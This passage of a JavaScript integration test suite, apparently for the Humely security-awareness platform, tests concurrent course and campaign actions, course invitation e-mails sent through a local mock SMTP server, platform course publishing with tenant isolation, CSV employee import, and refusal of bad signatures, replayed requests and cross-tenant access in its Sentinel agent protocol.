  assert(launchX.status < 300 && launchY.status < 300, 'both campaigns sharing the same course launch successfully');
  const trackX = launchX.body._devTrackingUrls[0].trackingUrl;
  const trackY = launchY.body._devTrackingUrls[0].trackingUrl;
  // Delivery runs through the BullMQ worker asynchronously, like every other test clicking a just-launched campaign's link.
  for (let attempt = 0; attempt < 15; attempt++) {
    const [rx, ry] = await Promise.all([api(`/campaigns/${campaignX.body.id}/report`, {}, A), api(`/campaigns/${campaignY.body.id}/report`, {}, A)]);
    if (rx.body.kpis.sent >= 1 && ry.body.kpis.sent >= 1) break;
    await new Promise((resolve) => setTimeout(resolve, 300));
  }
  const [clickX, clickY] = await Promise.all([fetch(trackX, { redirect: 'manual' }), fetch(trackY, { redirect: 'manual' })]);
  assert(clickX.status < 500 && clickY.status < 500, `two truly simultaneous clicks, on two different campaigns that share the same course for the same person, never crash either one (got ${clickX.status}, ${clickY.status})`);
  await smtp.close();
  // The mock is gone: org A's sending settings must not keep pointing at it (every later org A campaign failed on a closed port).
  await api('/settings/smtp', { method: 'DELETE' }, A);

  // --- two simultaneous "start" calls on the same link resume the exact same attempt (#1) — never two attempt rows ---
  const starter = await api('/employees', { method: 'POST', body: JSON.stringify({ email: `concurrency-starter-${stamp}@example.com`, firstName: 'Conc', lastName: 'Starter' }) }, A);
  const assignedStarter = await api('/training-assignments', { method: 'POST', body: JSON.stringify({ trainingId, employeeIds: [starter.body.id] }) }, A);
  const starterToken = assignedStarter.body.created[0].path.replace('/cours/', '');
  const [start1, start2] = await Promise.all([1, 2].map(() => fetch(`${API_URL}/public/course/${starterToken}/start`, { method: 'POST' }).then((r) => r.json())));
  assert(start1.attemptNumber === 1 && start2.attemptNumber === 1, `two simultaneous start() calls both resolve to the SAME attempt #1 (got ${start1.attemptNumber}, ${start2.attemptNumber})`);

  // --- two simultaneous "complete" calls on the same open attempt: exactly one succeeds, the other is refused —
  // never two closed attempts, never XP or a risk recalculation fired twice for the same completion ---
  const finisher = await api('/employees', { method: 'POST', body: JSON.stringify({ email: `concurrency-finisher-${stamp}@example.com`, firstName: 'Conc', lastName: 'Finisher' }) }, A);
  const assignedFinisher = await api('/training-assignments', { method: 'POST', body: JSON.stringify({ trainingId, employeeIds: [finisher.body.id] }) }, A);
  const finisherToken = assignedFinisher.body.created[0].path.replace('/cours/', '');
  await fetch(`${API_URL}/public/course/${finisherToken}/start`, { method: 'POST' });
  const [complete1, complete2] = await Promise.all([
    fetch(`${API_URL}/public/course/${finisherToken}/complete`, { method: 'POST' }),
    fetch(`${API_URL}/public/course/${finisherToken}/complete`, { method: 'POST' }),
  ]);
  assert([complete1.status, complete2.status].sort().join() === '200,409', `two simultaneous complete() calls on the same attempt: exactly one succeeds and the other is refused (got ${complete1.status}, ${complete2.status})`);
}

// A tiny SMTP server: speaks just enough of the protocol for nodemailer (EHLO, AUTH, MAIL, RCPT, DATA), records every message it
// accepts, and can refuse a recipient — so the course e-mail is tested for real, end to end, without any external service.
async function startMockSmtp({ rejectRecipient = null } = {}) {
  const messages = [];
  const server = net.createServer((socket) => {
    let buffer = '';
    let data = '';
    let inData = false;
    let stage = null;
    let mail = { from: '', to: [] };
    socket.on('error', () => {});
    socket.write('220 mock ESMTP\r\n');
    socket.on('data', (chunk) => {
      buffer += chunk.toString('utf8');
      for (let i = buffer.indexOf('\r\n'); i !== -1; i = buffer.indexOf('\r\n')) {
        const line = buffer.slice(0, i);
        buffer = buffer.slice(i + 2);
        if (inData) {
          if (line === '.') { inData = false; messages.push({ ...mail, raw: data }); data = ''; socket.write('250 queued\r\n'); } else data += `${line.startsWith('..') ? line.slice(1) : line}\r\n`;
          continue;
        }
        if (stage === 'user') { stage = 'pass'; socket.write('334 UGFzc3dvcmQ6\r\n'); continue; }
        if (stage === 'pass') { stage = null; socket.write('235 ok\r\n'); continue; }
        const cmd = line.toUpperCase();
        if (cmd.startsWith('EHLO') || cmd.startsWith('HELO')) socket.write('250-mock\r\n250-AUTH PLAIN LOGIN\r\n250 8BITMIME\r\n');
        else if (cmd.startsWith('AUTH PLAIN')) socket.write('235 ok\r\n');
        else if (cmd.startsWith('AUTH LOGIN')) { stage = 'user'; socket.write('334 VXNlcm5hbWU6\r\n'); }
        else if (cmd.startsWith('MAIL FROM')) { mail = { from: line, to: [] }; socket.write('250 ok\r\n'); }
        else if (cmd.startsWith('RCPT TO')) { if (rejectRecipient && line.toLowerCase().includes(rejectRecipient)) socket.write('550 5.1.1 no such user\r\n'); else { mail.to.push(line); socket.write('250 ok\r\n'); } }
        else if (cmd === 'DATA') { inData = true; socket.write('354 go\r\n'); }
        else if (cmd === 'QUIT') { socket.write('221 bye\r\n'); socket.end(); }
        else socket.write('250 ok\r\n');
      }
    });
  });
  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
  return { messages, port: server.address().port, close: () => new Promise((resolve) => server.close(resolve)) };
}

const decodeQuotedPrintable = (raw) => raw.replace(/=\r?\n/g, '').replace(/=([0-9A-F]{2})/g, (_, hex) => String.fromCharCode(parseInt(hex, 16)));
async function waitFor(check, timeoutMs = 10_000) {
  const end = Date.now() + timeoutMs;
  while (Date.now() < end) { const value = await check(); if (value) return value; await new Promise((r) => setTimeout(r, 150)); }
  return null;
}

async function testCourseInviteEmail(orgA) {
  console.log('\nCourse e-mail: personal link sent by e-mail — real SMTP round trip, statuses, resend, safety');
  const stamp = Date.now();
  const analyst = await login('analyst@humely.io', 'password');
  const owner = await signup('Owner Mail', `Acme Mail ${stamp}`, `owner-mail-${stamp}@example.com`);
  const C = owner.accessToken;

  const person = async (first) => (await api('/employees', { method: 'POST', body: JSON.stringify({ email: `${first.toLowerCase()}-${stamp}@example.com`, firstName: first, lastName: 'Courrier' }) }, C)).body;
  const course = await api('/trainings', { method: 'POST', body: JSON.stringify({ title: `Formation courrier ${stamp}`, description: 'Comprendre les bons réflexes.', durationMinutes: 12 }) }, C);
  const trainingId = course.body.id;
  await api(`/trainings/${trainingId}/content`, { method: 'PATCH', body: JSON.stringify({ revision: 0, content: { version: 1, objectives: [], sections: [{ id: 's', title: '', items: [{ id: 'k', type: 'KEY_POINT', title: 't', body: 'b' }, { id: 'q', type: 'QUESTION', kind: 'SINGLE', prompt: 'Q ?', description: '', options: [{ id: 'a', text: 'A' }, { id: 'b', text: 'B' }], correctOptionIds: ['a'], explanationCorrect: '', explanationIncorrect: '' }] }] } }) }, C);
  await api(`/trainings/${trainingId}/publish`, { method: 'POST' }, C);
  const rowOf = async (employeeId) => (await api(`/training-reports/courses/${trainingId}`, {}, C)).body.people.find((p) => p.employeeId === employeeId);
  const settled = (employeeId) => waitFor(async () => { const r = await rowOf(employeeId); return r && r.inviteStatus !== 'PENDING' ? r : null; });

  // --- no server configured: said honestly, the assignment itself still works ---
  const status0 = await api('/training-assignments/email-status', {}, C);
  assert(status0.status === 200 && status0.body.canSend === false && status0.body.mode === 'none', `with no SMTP the organization is told it cannot send (got ${JSON.stringify(status0.body)})`);
  const ann = await person('Ann');
  const first = await api('/training-assignments', { method: 'POST', body: JSON.stringify({ trainingId, employeeIds: [ann.id] }) }, C);
  assert(first.status === 201 && first.body.created.length === 1 && first.body.created[0].invite === 'PENDING', 'assigning still succeeds and reports the e-mail as pending');
  const annRow = await settled(ann.id);
  assert(annRow && annRow.inviteStatus === 'FAILED' && /Aucun serveur d’envoi/.test(annRow.inviteError), `nothing is reported as sent that was not: FAILED with a clear reason (got ${annRow?.inviteStatus} / ${annRow?.inviteError})`);

  // --- a real SMTP round trip ---
  const smtp = await startMockSmtp({ rejectRecipient: 'frank' });
  try {
    const put = await api('/settings/smtp', { method: 'PUT', body: JSON.stringify({ host: '127.0.0.1', port: smtp.port, encryption: 'NONE', username: 'mailer', password: 'secret-pass', fromEmail: 'formation@acme-test.fr', fromName: 'Acme Sécurité' }) }, C);
    assert(put.status === 200, `the organization's SMTP is configured (got ${put.status})`);
    const status1 = await api('/training-assignments/email-status', {}, C);
    assert(status1.body.canSend === true && status1.body.mode === 'org-smtp' && status1.body.fromEmail === 'formation@acme-test.fr' && !JSON.stringify(status1.body).includes('secret-pass'), 'the dialog learns which identity mails leave from — and never a credential');

    const preview = await api('/training-assignments/email-preview', { method: 'POST', body: JSON.stringify({ trainingId }) }, C);
    assert(preview.status === 201 && preview.body.subject.includes(`Formation courrier ${stamp}`) && preview.body.html.includes('12 min') && preview.body.html.includes('1 question<') && !/<img/i.test(preview.body.html), 'the e-mail can be previewed before sending (course facts, no image)');

    const carol = await person('Carol');
    const dan = await person('Dan');
    const batch = await api('/training-assignments', { method: 'POST', body: JSON.stringify({ trainingId, employeeIds: [carol.id, dan.id] }) }, C);
    const carolRow = await settled(carol.id);
    const danRow = await settled(dan.id);
    assert(carolRow?.inviteStatus === 'SENT' && danRow?.inviteStatus === 'SENT' && carolRow.inviteSentAt, `both people are marked SENT with a date (got ${carolRow?.inviteStatus}/${danRow?.inviteStatus})`);
    assert(smtp.messages.length === 2, `exactly one message per person reached the SMTP server (got ${smtp.messages.length})`);
    const forCarol = smtp.messages.find((m) => m.to.some((t) => t.includes(`carol-${stamp}@example.com`)));
    const rawCarol = decodeQuotedPrintable(forCarol.raw);
    const carolPath = batch.body.created.find((c) => c.employeeId === carol.id).path;
    assert(forCarol.from.includes('formation@acme-test.fr') && /From:[^\n]*Acme_S[^\n]*<formation@acme-test\.fr>/i.test(rawCarol), 'the message leaves from the organization\'s own configured identity (name and address)');
    assert(rawCarol.includes(carolPath) && rawCarol.includes('Bonjour Carol,') && rawCarol.includes(`Acme Mail ${stamp}`) && rawCarol.includes(`Formation courrier ${stamp}`), 'it carries HER personal link, her first name, the organization and the course');
    assert(!/<img/i.test(rawCarol) && !/<script/i.test(rawCarol) && /Auto-Submitted: auto-generated/i.test(rawCarol) && /text\/plain/i.test(rawCarol) && /text\/html/i.test(rawCarol), 'no image or script, flagged as automatic, with both a plain-text and an HTML part');
    assert(!rawCarol.includes(batch.body.created.find((c) => c.employeeId === dan.id).path), 'and never anybody else\'s link');

    // --- opting out ---
    const erin = await person('Erin');
    const quiet = await api('/training-assignments', { method: 'POST', body: JSON.stringify({ trainingId, employeeIds: [erin.id], sendEmail: false }) }, C);
    assert(quiet.body.created[0].invite === 'NOT_SENT' && (await rowOf(erin.id)).inviteStatus === 'NOT_SENT', 'sendEmail:false sends nothing and says NOT_SENT');
    await new Promise((r) => setTimeout(r, 400));
    assert(smtp.messages.length === 2, 'and no message reached the server');

    // --- a refusing server: FAILED with a reason, the assignment stays ---
    const frank = await person('Frank');
    await api('/training-assignments', { method: 'POST', body: JSON.stringify({ trainingId, employeeIds: [frank.id] }) }, C);
    const frankRow = await settled(frank.id);
    assert(frankRow?.inviteStatus === 'FAILED' && /Adresse refusée/.test(frankRow.inviteError) && !/550|stack|at /.test(frankRow.inviteError), `a refused address is FAILED with a human reason (got ${frankRow?.inviteError})`);
    assert(frankRow.assignmentId && (await rowOf(frank.id)), 'the assignment itself is kept, so the link can still be copied or the e-mail resent');

    // --- resend rotates the link and sends again ---
    const oldToken = carolPath.replace('/cours/', '');
    const resent = await api(`/training-assignments/${carolRow.assignmentId}/resend`, { method: 'POST' }, C);
    assert(resent.status === 201 && resent.body.invite === 'PENDING' && resent.body.path !== carolPath, 'resending generates a new link');
    await settled(carol.id);
    assert(await waitFor(() => smtp.messages.length === 3), 'and a third message is delivered');
    assert(decodeQuotedPrintable(smtp.messages[2].raw).includes(resent.body.path), 'containing the NEW link');
    assert((await api(`/public/course/${oldToken}`)).status === 404 && (await api(`/public/course/${resent.body.path.replace('/cours/', '')}`)).status === 200, 'the previous link no longer works, the new one does');

    // --- guards ---
    assert((await api(`/training-assignments/${carolRow.assignmentId}/resend`, { method: 'POST' }, analyst.accessToken)).status === 403, 'an ANALYST cannot resend');
    assert((await api('/training-assignments/email-status', {}, analyst.accessToken)).status === 403, 'nor read the sending status');
    assert((await api('/training-assignments/email-preview', { method: 'POST', body: JSON.stringify({ trainingId }) }, analyst.accessToken)).status === 403, 'nor preview the e-mail');
    assert((await api(`/training-assignments/${carolRow.assignmentId}/resend`, { method: 'POST' }, orgA.accessToken)).status === 404, 'another organization cannot resend my assignment');
    assert((await api('/training-assignments/email-preview', { method: 'POST', body: JSON.stringify({ trainingId }) }, orgA.accessToken)).status === 404, 'nor preview my course');
    const off = await api(`/employees/${dan.id}`, { method: 'PATCH', body: JSON.stringify({ status: 'INACTIVE' }) }, C);
    if (off.status === 200) assert((await api(`/training-assignments/${danRow.assignmentId}/resend`, { method: 'POST' }, C)).status === 409, 'an inactive person is never e-mailed');
  } finally {
    await api('/settings/smtp', { method: 'DELETE' }, C);
    await smtp.close();
  }
}

async function testPlatformCourses(orgA, orgB) {
  console.log('\nHumely platform courses: staff studio, publication to every tenant, isolation, assignment');
  const stamp = Date.now();
  const A = orgA.accessToken;
  const B = orgB.accessToken;
  const admin = (await adminLogin()).accessToken;
  const title = `Formation Humely ${stamp}`;
  const doc = { version: 1, objectives: ['Comprendre'], sections: [{ id: 's', title: 'Intro', items: [{ id: 'k', type: 'KEY_POINT', title: 'À retenir', body: 'Vérifiez l’expéditeur.' }, { id: 'q', type: 'QUESTION', kind: 'SINGLE', prompt: 'Que faire ?', description: '', options: [{ id: 'a', text: 'Cliquer' }, { id: 'b', text: 'Vérifier' }], correctOptionIds: ['b'], explanationCorrect: 'Bien.', explanationIncorrect: 'Non.' }] }] };

  // --- only Humely staff reach the admin studio API ---
  assert((await api('/admin/trainings')).status === 401, 'the admin trainings API requires authentication');
  assert((await api('/admin/trainings', {}, A)).status === 403 && (await api('/admin/trainings', { method: 'POST', body: JSON.stringify({ title }) }, A)).status === 403, 'a tenant OWNER cannot list or create platform courses (403)');

  // --- staff create a platform DRAFT with the same studio ---
  const created = await api('/admin/trainings', { method: 'POST', body: JSON.stringify({ title, description: 'Pour tous', category: 'Phishing', organizationId: orgA.organizationId ?? 'x' }) }, admin);
  assert(created.status === 400, 'an organizationId in the body is refused outright (the owner is decided by the server)');
  const ok = await api('/admin/trainings', { method: 'POST', body: JSON.stringify({ title, description: 'Pour tous', category: 'Phishing' }) }, admin);
  const id = ok.body.id;
  assert(ok.status === 201 && ok.body.isPlatform === true && ok.body.scope === 'PLATFORM' && ok.body.status === 'DRAFT' && ok.body.canEdit === true, `staff create a PLATFORM draft (got ${ok.status} ${ok.body.scope} ${ok.body.status})`);
  const twin = await api('/admin/trainings', { method: 'POST', body: JSON.stringify({ title }) }, admin);
  assert(twin.status === 201 && twin.body.slug !== ok.body.slug, 'two platform courses with the same title get distinct slugs');
  const content0 = await api(`/admin/trainings/${id}/content`, {}, admin);
  assert(content0.status === 200 && content0.body.revision === 0, 'the platform course opens on a draft at revision 0, like any course');

  // --- a draft is invisible to every tenant ---
  const findIn = async (token) => (await api(`/trainings?search=${encodeURIComponent(title)}&limit=50`, {}, token)).body.data.filter((c) => c.title === title);
  assert((await findIn(A)).length === 0 && (await findIn(B)).length === 0, 'an unpublished platform course is not in any organization\'s library');
  assert((await api(`/trainings/${id}`, {}, A)).status === 404 && (await api(`/trainings/${id}/published-content`, {}, A)).status === 404, 'nor reachable by id (404) or by its content');

  // --- authoring goes through the same validation and revision lock ---
  const saved = await api(`/admin/trainings/${id}/content`, { method: 'PATCH', body: JSON.stringify({ revision: 0, content: doc }) }, admin);
  assert(saved.status === 200 && saved.body.revision === 1, 'staff autosave a valid document (revision 1)');
  assert((await api(`/admin/trainings/${id}/content`, { method: 'PATCH', body: JSON.stringify({ revision: 0, content: doc }) }, admin)).status === 409, 'a stale revision is refused (409)');
  assert((await api(`/admin/trainings/${id}/content`, { method: 'PATCH', body: JSON.stringify({ revision: 1, content: { ...doc, version: 9 } }) }, admin)).status === 400, 'an invalid document is refused (400)');
  const emptyTitle = await api('/admin/trainings', { method: 'POST', body: JSON.stringify({ title: `Vide ${stamp}` }) }, admin);
  assert((await api(`/admin/trainings/${emptyTitle.body.id}/publish`, { method: 'POST' }, admin)).status === 400, 'an empty course cannot be published');

  // --- publishing puts it in EVERY organization's library ---
  const published = await api(`/admin/trainings/${id}/publish`, { method: 'POST' }, admin);
  assert(published.status === 201 && published.body.status === 'PUBLISHED' && published.body.versionNumber === 1, `staff publish (got ${published.status})`);
  const inA = await findIn(A);
  const inB = await findIn(B);
  assert(inA.length === 1 && inB.length === 1 && inA[0].id === id && inA[0].isPlatform === true && inA[0].studio === true, 'once published, the course is in the library of organization A and of organization B');
  const detailA = (await api(`/trainings/${id}`, {}, A)).body;
  assert(detailA.canEdit === false && detailA.isPlatform === true, 'a tenant sees it as a Humely course, not editable');
  assert((await api(`/trainings/${id}`, { method: 'PATCH', body: JSON.stringify({ title: 'Piraté' }) }, A)).status === 403 && (await api(`/trainings/${id}/content`, {}, A)).status === 403 && (await api(`/trainings/${id}/publish`, { method: 'POST' }, A)).status === 403 && (await api(`/trainings/${id}`, { method: 'DELETE' }, A)).status === 403, 'a tenant cannot edit, read the draft of, publish or archive it (403)');
  assert((await api(`/trainings/${id}/content`, { method: 'PATCH', body: JSON.stringify({ revision: 1, content: doc }) }, B)).status === 403, 'nor overwrite its content from another organization');
  const pub = await api(`/trainings/${id}/published-content`, {}, B);
  assert(pub.status === 200 && pub.body.versionNumber === 1 && pub.body.content.sections[0].items.length === 2, 'any organization can preview the published content');
  assert((await api(`/admin/trainings/${detailA.id}`, {}, admin)).status === 200 && (await api(`/admin/trainings/${(await api('/trainings', { method: 'POST', body: JSON.stringify({ title: `Tenant ${stamp}` }) }, A)).body.id}`, {}, admin)).status === 404, 'staff address platform courses only: an organization\'s own course is a 404 through the admin API');

  // --- editing after publication never touches what tenants play ---
  const draftAfter = await api(`/admin/trainings/${id}/content`, {}, admin);
  await api(`/admin/trainings/${id}/content`, { method: 'PATCH', body: JSON.stringify({ revision: draftAfter.body.revision, content: { ...doc, objectives: ['Changé'] } }) }, admin);
  assert((await api(`/trainings/${id}/published-content`, {}, A)).body.content.objectives[0] === 'Comprendre', 'a new draft does not change the published version tenants see');

  // --- a tenant can assign it and the person can take it ---
  const emp = (await api('/employees', { method: 'POST', body: JSON.stringify({ email: `platform-${stamp}@example.com`, firstName: 'Plat', lastName: 'Form' }) }, A)).body;
  const assigned = await api('/training-assignments', { method: 'POST', body: JSON.stringify({ trainingId: id, employeeIds: [emp.id], sendEmail: false }) }, A);
  assert(assigned.status === 201 && assigned.body.created.length === 1, `organization A assigns the Humely course to its employee (got ${assigned.status})`);
  const token = assigned.body.created[0].path.split('/cours/')[1];
  const player = await api(`/public/course/${token}`);
  assert(player.status === 200 && player.body.title === title && player.body.questionCount === 1, 'the employee opens the platform course from their link');
  const ownerOfAssignment = await api('/training-reports/courses', {}, A);
  assert(JSON.stringify(ownerOfAssignment.body).includes(title), 'it appears in organization A\'s training report');
  assert(!JSON.stringify((await api('/training-reports/courses', {}, B)).body).includes(title), 'and not in organization B\'s (assignments stay per tenant)');
  const foreignEmp = (await api('/employees', { method: 'POST', body: JSON.stringify({ email: `platform-b-${stamp}@example.com`, firstName: 'B', lastName: 'B' }) }, B)).body;
  assert((await api('/training-assignments', { method: 'POST', body: JSON.stringify({ trainingId: id, employeeIds: [emp.id], sendEmail: false }) }, B)).status === 400, 'organization B cannot assign organization A\'s employee');
  assert((await api('/training-assignments', { method: 'POST', body: JSON.stringify({ trainingId: id, employeeIds: [foreignEmp.id], sendEmail: false }) }, B)).status === 201, 'organization B assigns the same Humely course to its own employee');
  const legacy = (await api('/trainings?scope=PLATFORM&limit=50', {}, A)).body.data.find((c) => c.studio === false);
  if (legacy) assert((await api('/training-assignments', { method: 'POST', body: JSON.stringify({ trainingId: legacy.id, employeeIds: [emp.id], sendEmail: false }) }, A)).status === 400, 'a legacy Humely course (no studio version) still cannot be assigned');

  // --- archiving removes it from every library, without breaking what was assigned ---
  assert((await api(`/admin/trainings/${id}`, { method: 'DELETE' }, admin)).status === 200, 'staff archive the course');
  assert((await findIn(A)).length === 0 && (await findIn(B)).length === 0, 'it leaves every organization\'s library');
  assert((await api(`/public/course/${token}`)).status === 200, 'the existing assignment keeps working');
  const listed = (await api('/admin/trainings?status=ARCHIVED', {}, admin)).body.data;
  assert(listed.some((c) => c.id === id) && !(await api('/admin/trainings', {}, admin)).body.data.some((c) => c.id === id), 'staff still find it under "Archivées", not in the default list');
  await api(`/admin/trainings/${twin.body.id}`, { method: 'DELETE' }, admin);
  await api(`/admin/trainings/${emptyTitle.body.id}`, { method: 'DELETE' }, admin);
}

async function testEmployeeImportTemplate(orgA) {
  console.log('\nEmployee import: the downloadable template (BOM + semicolons) imports as is');
  const stamp = Date.now();
  // Exactly what web/src/lib/employee-import-template.ts produces, with the example lines replaced by real ones.
  const csv = `\uFEFFemail;first_name;last_name;department\r\nimport-a-${stamp}@example.com;Anne;Test;Finance\r\nimport-b-${stamp}@example.com;"Jean; Paul";Test;Ressources humaines\r\n`;
  const { status, body } = await api('/employees/import', { method: 'POST', body: JSON.stringify({ csv }) }, orgA.accessToken);
  assert(status === 201 && body.successCount === 2 && body.failureCount === 0, `a semicolon file with a BOM imports (got ${status} ${JSON.stringify(body).slice(0, 120)})`);
  const { body: list } = await api(`/employees?search=import-b-${stamp}`, {}, orgA.accessToken);
  assert(JSON.stringify(list).includes('Jean; Paul'), 'a quoted field containing the delimiter is kept whole');
  const comma = await api('/employees/import', { method: 'POST', body: JSON.stringify({ csv: `email,first_name,last_name\nimport-c-${stamp}@example.com,C,Test` }) }, orgA.accessToken);
  assert(comma.body.successCount === 1, 'a comma-separated file still imports');
  const wrong = await api('/employees/import', { method: 'POST', body: JSON.stringify({ csv: `Email;Prénom;Nom\nx@example.com;A;B` }) }, orgA.accessToken);
  assert(wrong.status === 409 || wrong.body.successCount === 1, 'a differently named e-mail column is either rejected clearly or read (never silently mangled)');
}

/** Humely Sentinel: everything that needs no Microsoft runs against any instance. The Microsoft part needs test/mock-graph-server.mjs and an API started with
 * SENTINEL_MICROSOFT_CLIENT_ID, SENTINEL_MICROSOFT_CLIENT_SECRET and SENTINEL_GRAPH_TEST_HOST, then SENTINEL_GRAPH_MOCK_URL here. These are simulated directories: nothing here proves an integration with a real tenant or domain. */
async function testSentinel(orgA, orgB) {
  console.log('\nHumely Sentinel: tenant isolation, permissions, agent protocol, truth of results');
  const { createHash, generateKeyPairSync, randomUUID, sign: edSign } = await import('node:crypto');
  const stamp = Date.now();
  const A = orgA.accessToken;
  const B = orgB.accessToken;
  const q = (path, token, options = {}) => api(`/sentinel${path}`, options, token);
  const post = (path, token, body) => q(path, token, { method: 'POST', body: JSON.stringify(body ?? {}) });
  const del = (path, token) => q(path, token, { method: 'DELETE' });
  const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

  const unauth = await q('/overview');
  assert(unauth.status === 401, 'Sentinel requires authentication');
  const empty = await q('/overview', A);
  assert(empty.status === 200 && empty.body.metrics === null, 'with nothing connected, the overview has no metrics rather than zeros');
  assert((await q('/controls', A)).body.length === 0, 'with nothing connected, no control claims a result');

  await createMember({ firstName: 'Sen', lastName: 'Analyst', email: `sentinel-analyst-${stamp}@example.com`, password: 'Password123!', role: 'ANALYST' }, A);
  await createMember({ firstName: 'Sen', lastName: 'Reader', email: `sentinel-reader-${stamp}@example.com`, password: 'Password123!', role: 'ANALYST', permissionGrants: ['sentinel.view'] }, A);
  await createMember({ firstName: 'Sen', lastName: 'Admin', email: `sentinel-admin-${stamp}@example.com`, password: 'Password123!', role: 'ADMIN' }, A);
  const analyst = (await login(`sentinel-analyst-${stamp}@example.com`, 'Password123!')).accessToken;
  const reader = (await login(`sentinel-reader-${stamp}@example.com`, 'Password123!')).accessToken;
  const admin = (await login(`sentinel-admin-${stamp}@example.com`, 'Password123!')).accessToken;

  for (const path of ['/overview', '/identities', '/findings', '/recommendations', '/connections', '/correlations', '/history', '/controls']) assert((await q(path, analyst)).status === 403, `a plain analyst cannot read ${path}`);
  assert((await q('/overview', reader)).status === 200, 'sentinel.view reads');
  assert((await post('/connections/ad', reader, { label: 'x' })).status === 403, 'sentinel.view cannot connect an environment');
  assert((await q('/findings/export.csv', reader)).status === 403, 'sentinel.view cannot export');
  assert((await post('/connections/ad', admin, { label: 'via admin' })).status === 201, 'an ADMIN can connect by default');
  assert((await api('/sentinel/settings', { method: 'PUT', body: JSON.stringify({ inactivityDays: 60, staleAfterHours: 48, retentionDays: 90 }) }, admin)).status === 403, 'an ADMIN does not get sentinel.admin by default');

  const adConn = (await post('/connections/ad', A, { label: 'Domaine test' })).body;
  assert(Boolean(adConn.id), 'an owner creates an Active Directory connection');

  // Enrolment.
  const issued = await post(`/connections/${adConn.id}/agents`, A, { name: 'Agent test' });
  assert(issued.status === 201 && issued.body.enrollmentToken.startsWith('hse_'), 'an enrolment token is issued');
  const crossEnroll = await post(`/connections/${adConn.id}/agents`, B, { name: 'Autre' });
  assert(crossEnroll.status === 404, `another organisation cannot enrol an agent on this connection (got ${crossEnroll.status})`);
  const enrollBad = await api('/sentinel/agent/enroll', { method: 'POST', body: JSON.stringify({ enrollmentToken: 'hse_wrong', agentVersion: '1' }) });
  assert(enrollBad.status === 401, 'a wrong token is refused');
  const enrollForged = await api('/sentinel/agent/enroll', { method: 'POST', body: JSON.stringify({ enrollmentToken: issued.body.enrollmentToken, agentVersion: '1', organizationId: orgB.user.tenantId }) });
  assert(enrollForged.status === 400, 'an enrolment cannot name an organisation');
  // Protocol 2 (SEC-03): the agent makes its Ed25519 key pair; only the public key is sent, and Humely never returns nor keeps a secret.
  const newKeys = () => {
    const pair = generateKeyPairSync('ed25519');
    return { publicKey: pair.publicKey.export({ format: 'der', type: 'spki' }).toString('base64'), privateKey: pair.privateKey };
  };
  const agentKeys = newKeys();
  const noKey = await api('/sentinel/agent/enroll', { method: 'POST', body: JSON.stringify({ enrollmentToken: issued.body.enrollmentToken, agentVersion: '1.0.0' }) });
  assert(noKey.status === 400 && noKey.body?.code === 'PUBLIC_KEY_REQUIRED', 'an agent without a public key (older than 1.1.0) cannot enrol: no new shared secret is ever created');
  const enrolled = await api('/sentinel/agent/enroll', { method: 'POST', body: JSON.stringify({ enrollmentToken: issued.body.enrollmentToken, agentVersion: '1.1.0', publicKey: agentKeys.publicKey }) });
  assert(enrolled.status === 200 && Boolean(enrolled.body.agentId) && !('secret' in enrolled.body), 'a valid token registers the agent\'s public key, and no secret comes back (the refused attempt did not burn the token)');
  const { agentId } = enrolled.body;
  const secret = agentKeys.privateKey;
  assert((await api('/sentinel/agent/enroll', { method: 'POST', body: JSON.stringify({ enrollmentToken: issued.body.enrollmentToken, agentVersion: '1.1.0', publicKey: newKeys().publicKey }) })).status === 401, 'the token works only once');

  // Signed requests.
  let lastTs = Date.now();
  // `key` is the agent's private key (protocol 2): an Ed25519 signature of the same signed content as before.
  const sign = (id, key, method, path, ts, raw) => edSign(null, Buffer.from(`${method}\n${path}\n${ts}\n${createHash('sha256').update(raw).digest('hex')}`), key).toString('base64url');
  const apiPrefix = new URL(API_URL).pathname.replace(/\/$/, '');
  const agentCall = async (route, body, { id = agentId, key = secret, ts, signature } = {}) => {
    const path = `${apiPrefix}/sentinel/agent${route}`;
    const raw = body === undefined ? '' : JSON.stringify(body);
    lastTs = Math.max(Date.now(), lastTs + 1);
    const timestamp = String(ts ?? lastTs);
    const response = await fetch(`${new URL(API_URL).origin}${path}`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-humely-agent-id': id, 'x-humely-timestamp': timestamp, 'x-humely-signature': signature ?? sign(id, key, 'POST', path, timestamp, raw) }, body: raw === '' ? undefined : raw });
    // Opening a run is limited to 10 a minute (kept on purpose). The suite opens about that many: past it, wait for the next window, signed anew.
    if (response.status === 429 && route === '/runs' && ts === undefined && signature === undefined) {
      console.log('  (agent run limit reached: waiting for the next minute)');
      await sleep(61_000);
      return agentCall(route, body, { id, key });
    }
    return { status: response.status, body: await response.json().catch(() => null), timestamp, raw };
  };
  assert((await agentCall('/heartbeat', { agentVersion: '1.0.0' })).status === 200, 'a signed heartbeat is accepted');
  assert((await agentCall('/heartbeat', {}, { key: newKeys().privateKey })).status === 401, 'a signature by another key is refused');
  assert((await agentCall('/heartbeat', {}, { id: randomUUID() })).status === 401, 'an unknown agent is refused');
  assert((await agentCall('/heartbeat', {}, { ts: Date.now() - 3_600_000 })).status === 401, 'an old timestamp is refused');
  const unsigned = await fetch(`${new URL(API_URL).origin}${apiPrefix}/sentinel/agent/runs`, { method: 'POST' });
  assert(unsigned.status === 401, 'an unsigned request is refused');
  const first = await agentCall('/heartbeat', {});
  const replayPath = `${apiPrefix}/sentinel/agent/heartbeat`;
  const replay = await fetch(`${new URL(API_URL).origin}${replayPath}`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-humely-agent-id': agentId, 'x-humely-timestamp': first.timestamp, 'x-humely-signature': sign(agentId, secret, 'POST', replayPath, first.timestamp, first.raw) }, body: first.raw });
  assert(replay.status === 401, 'replaying a captured request is refused');

  const guid = (n) => `00000000-0000-4000-8000-${String(n).padStart(12, '0')}`;
  const adUser = (n, over = {}) => ({ objectGuid: guid(n), sid: `S-1-5-21-9-9-9-${1000 + n}`, samAccountName: `user${n}`, userPrincipalName: `user${n}@corp.example`, displayName: `Utilisateur ${n}`, enabled: true, objectClass: 'user', whenCreated: '2020-01-01T00:00:00.000Z', lastLogonTimestamp: new Date(Date.now() - 86_400_000).toISOString(), pwdLastSet: null, primaryGroupRid: 513, passwordNeverExpires: false, passwordNotRequired: false, unconstrainedDelegation: false, constrainedDelegation: false, preAuthNotRequired: false, hasSpn: false, adminCount: false, ...over });
